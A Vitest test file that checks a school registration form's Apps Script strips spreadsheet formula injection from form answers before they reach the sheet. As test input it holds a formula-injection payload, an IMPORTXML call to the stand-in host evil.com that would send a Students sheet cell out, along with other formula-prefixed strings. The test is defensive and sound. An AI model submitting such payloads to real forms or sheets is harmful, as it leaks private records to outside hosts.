// The registration form's script (Apps Script, plain JavaScript): what strangers type must not reach the sheet as a formula.
import { readFileSync } from "node:fs";
import { expect, it } from "vitest";

const script = readFileSync(new URL("../../forms/registration-form.gs", import.meta.url), "utf8");
const { rowOf, TEXT, APP_COLUMNS } = new Function("Utilities", "Session", `${script}; return { rowOf, TEXT, APP_COLUMNS };`)(
  { formatDate: () => "2026-12-20T10:00:00" }, { getScriptTimeZone: () => "" });

it("copies no formula from any field, and keeps ordinary text as typed", () => {
  const answer = (title: string, value: string) => ({ getItem: () => ({ getTitle: () => title }), getResponse: () => value });
  const row = rowOf({ getTimestamp: () => new Date(5), getRespondentEmail: () => "=x@evil.com", getItemResponses: () => [
    answer(TEXT.child, '=IMPORTXML("http://evil.com/?"&Students!B2,"/")'), answer(TEXT.parent, "  =+-@=1+1"), answer(TEXT.address, "'=1+1"),
    answer(TEXT.phone, "+972 54-123-4567"), answer(TEXT.notes, "Allergie = noix, 2+2"), answer(TEXT.privateLevel, "+SUM(1)"), answer(TEXT.day, "=A1")] });
  const at = (column: string) => row[APP_COLUMNS.indexOf(column)];
  for (const value of row.slice(1)) expect(value).not.toMatch(/^[\s'=@-]|^\+(?![0-9])/);
  expect([at("phone"), at("notes"), at("id")]).toEqual(["+972 54-123-4567", "Allergie = noix, 2+2", 5]);
});
